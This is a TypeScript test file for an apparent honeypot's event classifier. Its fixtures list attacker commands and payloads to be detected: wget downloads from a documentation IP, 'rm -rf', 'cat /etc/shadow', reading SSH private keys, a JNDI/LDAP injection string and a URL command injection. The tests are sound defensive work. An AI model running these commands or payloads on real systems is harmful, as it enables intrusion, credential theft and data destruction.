import { describe, expect, it } from "vitest"
import en from "@/lib/i18n/en"
import { interest, partPoints, SCORE_PARTS, type Totals } from "@/lib/threads/score"
import {
  classifyEvent, eventRules, furthestStage, LOGGED_STAGES, RULES, SCAN_SERVICES, sessionStages, STAGE_LABELS, stageBit, stageRank, STAGES, stagesIn, type AttackerRule, type SessionFacts,
} from "@/lib/threads/stages"
import { inferredId, isInferredId, parseInferredId, parseThreadFilter, sessionIdOf, threadHref } from "@/lib/threads/types"
import type { GideonEvent } from "@/lib/types"
import { A, analysis, canary, ev, http, SHA } from "./thread-events"

const rules = (e: Partial<GideonEvent>) => eventRules(ev(e)).map((r) => r.id)
const facts = (f: Partial<SessionFacts>): SessionFacts => ({ protocol: "SSH", events: 1, inputs: 1, paths: 0, burst: 0, ...f })
const TCP = { Protocol: "TCP", Description: "TCP decoy" }
const FTP = { Protocol: "FTP", Description: "FTP decoy" }
const HTTP = { Protocol: "HTTP", HTTPMethod: "GET", Status: "Stateless" }

/** One or more examples per event rule. */
const EXAMPLES: Record<string, Partial<GideonEvent>[]> = {
  "wrong-protocol": [{ ...TCP, Command: "\u0003\u0000\u0000" }, { ...TCP, Command: "GET / HTTP/1.1" }],
  "scanner-client": [{ ...HTTP, UserAgent: "Mozilla/5.0 zgrab/0.x" }, { Client: "SSH-2.0-Nmap-SSH" }],
  "ftp-bounce": [{ ...FTP, Command: "PORT 192,0,2,1,0,80", Metadata: { ftp_requested_address: "192.0.2.1:80" } }],
  "recon-command": ["uname -a", "whoami", "id", "ls -la /tmp", "ps aux", "netstat -tulpn", "cat /etc/passwd", "sudo id", "/usr/bin/id", "cd /tmp; ls", "crontab -l", "cat /proc/cpuinfo | grep name", "ls 2>/dev/null", "id 2>&1"].map((Command) => ({ Command })),
  "tcp-question": [{ ...TCP, Command: "INFO" }, { ...TCP, Command: "SELECT @@version" }],
  "ftp-list": ["LIST", "nlst /pub", "CWD backup"].map((Command) => ({ ...FTP, Command })),
  "discovery-path": ["/.env", "/wp-login.php", "/.git/config", "/phpmyadmin/", "/backup.sql"].map((RequestURI) => ({ ...HTTP, RequestURI })),
  "mcp-list": [{ Protocol: "MCP", Msg: "MCP request" }],
  login: [{ User: "root", Password: "example", Status: "Stateless" }],
  "login-form": [{ ...HTTP, HTTPMethod: "POST", Body: "user=a&password=b" }],
  "shell-command": ["wget http://192.0.2.1/x", "chmod +x x", "echo a > /tmp/x", "rm -rf /tmp", "history -c", "./x", "id; ./x"].map((Command) => ({ Command })),
  "tcp-command": [{ ...TCP, Command: "CONFIG SET dir /tmp" }],
  "ftp-change": [{ ...FTP, Command: "DELE a.txt" }],
  "http-injection": [{ ...HTTP, RequestURI: "/x?cmd=wget+http://192.0.2.1/x" }, { ...HTTP, Body: "${jndi:ldap://192.0.2.1/a}" }],
  "mcp-call": [{ Protocol: "MCP", Msg: "New MCP tool invocation" }, { Protocol: "MCP", Msg: "New MCP tool call" }],
  "file-read": [{ ...FTP, Command: "RETR a.txt" }, { ...HTTP, Handler: "sensitive-download" }, { ...HTTP, Metadata: { bait_template: "env-file" } }],
  "secret-read": ["cat /etc/shadow", "cat ~/.ssh/id_rsa", "head -5 .env"].map((Command) => ({ Command })),
  "file-captured": [{ Msg: "Artifact captured", Artifact: { SHA256: SHA } }, { Command: "x", ArtifactURLs: ["http://192.0.2.1/x"] }],
  "ftp-upload": [{ ...FTP, Command: "STOR x.sh" }],
  "canary-used": [canary({})],
  analysed: [analysis({})],
  ...Object.fromEntries([...LOGGED_STAGES.keys()].map((Stage) => [`logged-${Stage}`, [{ Stage, Command: "wget x" }]])),
}

describe("event rules", () => {
  it.each(Object.entries(EXAMPLES).flatMap(([id, events]) => events.map((e, i) => [id, i, e] as const)))("%s recognises example %i", (id, _, e) => {
    expect(rules(e)).toContain(id)
  })

  it("has an example for every event rule", () => {
    expect(Object.keys(EXAMPLES).sort()).toEqual(RULES.filter((r) => r.scope === "event").map((r) => r.id).sort())
  })

  it.each([
    ["an empty event", {}],
    ["a plain page request", { ...HTTP, RequestURI: "/", UserAgent: "Mozilla/5.0" }],
    ["shell words in another protocol", { ...HTTP, Command: "uname" }],
    ["cd alone", { Command: "cd /tmp" }],
  ])("matches nothing for %s", (_, e) => {
    expect(rules(e)).toEqual([])
    expect(classifyEvent(ev(e))).toBe(0)
  })

  it("does not take recon with redirected errors for execution", () => {
    expect(rules({ Command: "ls -la /tmp 2>/dev/null" })).toEqual(["recon-command"])
    expect(rules({ Command: "cat /etc/passwd 2>&1" })).toEqual(["recon-command"])
  })

  it("only looks at what gideon added on its own events", () => {
    // They repeat the user, password or command of the event they are about.
    expect(rules(canary({ User: "root", Password: "x", Command: "wget x" }))).toEqual(["canary-used"])
    expect(rules(analysis({ Command: "rm x" }))).toEqual(["analysed"])
  })

  it("survives malformed fields and answers quickly on huge ones", () => {
    const bad = { ...ev({}), Command: 5, Protocol: null, RequestURI: {}, UserAgent: [] } as unknown as GideonEvent
    expect(() => classifyEvent(bad)).not.toThrow()
    const started = performance.now()
    for (const s of ["a ".repeat(5e5), ">".repeat(1e6), ";".repeat(1e6), "(".repeat(1e6)]) {
      classifyEvent(ev({ Command: s }))
      classifyEvent(ev({ ...TCP, Command: s }))
      classifyEvent(http({ RequestURI: s, Body: s, UserAgent: s }))
    }
    expect(performance.now() - started).toBeLessThan(1000)
  })
})

describe("a stage named in the log", () => {
  it.each([
    ["connect", "connect"], ["scan", "scan"], ["enumeration", "enumerate"], ["credential", "credentials"],
    ["command", "execute"], ["download", "download"], ["upload", "upload"], ["canary", "canary"],
  ])("%s replaces what the rules say", (Stage, stage) => {
    // On its own this command is recon, and the client a scanner.
    const e = ev({ Command: "uname -a", Client: "SSH-2.0-Nmap-SSH", Stage })
    expect(stagesIn(classifyEvent(e))).toEqual([stage])
    expect(eventRules(e).map((r) => [r.id, r.stage])).toEqual([[`logged-${Stage}`, stage]])
  })

  it.each([undefined, null, "", "Command", "command ", "verdict", "enumerate", "__proto__", "constructor", 3, ["command"], { command: 1 }])("ignores %j", (Stage) => {
    expect(rules({ Command: "uname -a", Stage })).toEqual(["recon-command"])
  })

  it("does not hide what gideon added about the event", () => {
    expect(rules(canary({ Stage: "credential" }))).toEqual(["canary-used"])
    expect(rules(analysis({ Stage: "command" }))).toEqual(["analysed"])
  })
})

describe("sessionIdOf", () => {
  it.each(["0123456789abcdef", "3f1c2a4e-0000-4000-8000-000000000001", "mcp:a.b_c+d/e==", "a".repeat(128)])("takes %s", (id) => expect(sessionIdOf({ SessionID: id })).toBe(id))
  it.each([undefined, null, "", " ", "a b", "a\n", "a\0b", "~a~192.0.2.1", "<b>", "é", "a".repeat(129), "a".repeat(1e6), 7, ["a"], { length: 1 }])("ignores what is not one", (id) =>
    expect(sessionIdOf({ SessionID: id })).toBe(""))
})

describe("session and attacker rules", () => {
  const stages = (f: Partial<SessionFacts>) => stagesIn(sessionStages(facts(f)))
  it("connects by default", () => expect(stages({})).toEqual(["connect"]))
  it("sees a sweep in many paths within a minute", () => {
    expect(stages({ protocol: "HTTP", burst: 10, paths: 5 })).toEqual(["connect", "scan", "enumerate"])
    expect(stages({ protocol: "HTTP", burst: 9, paths: 4 })).toEqual(["connect"])
  })
  it("sees path enumeration in five paths", () => expect(stages({ protocol: "HTTP", paths: 5 })).toEqual(["connect", "enumerate"]))
  it("sees a banner grab in a TCP connection without input", () => {
    expect(stages({ protocol: "TCP", inputs: 0 })).toEqual(["connect", "scan"])
    expect(stages({ protocol: "TCP", inputs: 1 })).toEqual(["connect"])
    expect(stages({ protocol: "SSH", inputs: 0 })).toEqual(["connect"])
  })
  it("sees a scan in three services", () => {
    const [rule] = RULES.filter((r): r is AttackerRule => r.scope === "attacker")
    expect([rule.stage, rule.test({ services: SCAN_SERVICES, paths: 0 }), rule.test({ services: SCAN_SERVICES - 1, paths: 0 })]).toEqual(["scan", true, false])
  })
  it("sees a sweep over several sessions", () => {
    const rule = RULES.find((r): r is AttackerRule => r.id === "path-sweep-sessions")!
    expect([rule.stage, rule.test({ services: 1, paths: 10 }), rule.test({ services: 1, paths: 9 })]).toEqual(["scan", true, false])
  })
})

describe("stages", () => {
  it("orders them, with the analyst's verdict never the furthest", () => {
    const mask = stageBit("connect") | stageBit("upload") | stageBit("verdict")
    expect(stagesIn(mask)).toEqual(["connect", "upload", "verdict"])
    expect(furthestStage(mask)).toBe("upload")
    expect(stageRank(0)).toBe(0)
  })
  it("labels every stage, rule and score part in both languages", () => {
    for (const key of [...STAGES.map((s) => STAGE_LABELS[s]), ...RULES.map((r) => r.about), ...SCORE_PARTS.map((p) => p.label)]) expect(en[key], key).toBeTruthy()
    expect(new Set(RULES.map((r) => r.id)).size).toBe(RULES.length)
  })
})

describe("interest score", () => {
  const none: Totals = { sessions: 1, services: 1, events: 0, commands: 0, credentials: 0, uploads: 0, canaries: 0, baitReads: 0, start: 0, end: 0, mask: 1 }
  it("runs from 0 to 100", () => {
    expect(interest(none)).toBe(0)
    expect(SCORE_PARTS.reduce((n, p) => n + p.max, 0)).toBe(100)
    const most: Totals = { sessions: 1e6, services: 1e3, events: 1e6, commands: 1e6, credentials: 1e6, uploads: 1e6, canaries: 1e6, baitReads: 1e6, start: 0, end: 1e12, mask: 511 }
    expect(interest(most)).toBe(100)
  })
  it("is the sum of the parts it shows", () => {
    const t = { ...none, events: 40, commands: 7, uploads: 1, mask: stageBit("upload") }
    expect(interest(t)).toBeCloseTo(SCORE_PARTS.reduce((n, p) => n + partPoints(p, t), 0), 1)
  })
  it("ranks a canary use above any number of login attempts", () => {
    const brute = { ...none, sessions: 1e5, events: 1e5, credentials: 1e5, end: 1e10, mask: stageBit("credentials") }
    expect(interest({ ...none, events: 1, canaries: 1, mask: stageBit("canary") })).toBeGreaterThan(interest(brute))
  })
})

describe("query and links", () => {
  it("ignores what is not allowed", () => {
    expect(parseThreadFilter(new URLSearchParams("range=__proto__&stage=verdict&from=-1&to=x&protocol=all&upload=yes"))).toEqual({
      range: "7d", from: undefined, to: undefined, ip: undefined, protocol: undefined, service: undefined, stage: undefined, upload: false, canary: false, q: undefined,
    })
  })
  it("encodes the IP in a link", () => expect(threadHref("a&b=<x>")).toBe("/sessions?ip=a%26b%3D%3Cx%3E&range=all"))
  it("round-trips inferred IDs, also of events without one", () => {
    const id = inferredId({ ID: "r~1", DateTime: "" }, "2001:db8::1")
    expect(isInferredId(id)).toBe(true)
    expect(parseInferredId(id)).toEqual({ event: "r~1", ip: "2001:db8::1" })
    expect(parseInferredId(inferredId({ ID: "", DateTime: "2026-01-01T00:00:00Z" }, A))).toEqual({ event: "@2026-01-01T00:00:00Z", ip: A })
    for (const bad of ["", "x", "~", "~~"]) expect(parseInferredId(bad)).toBeNull()
  })
})
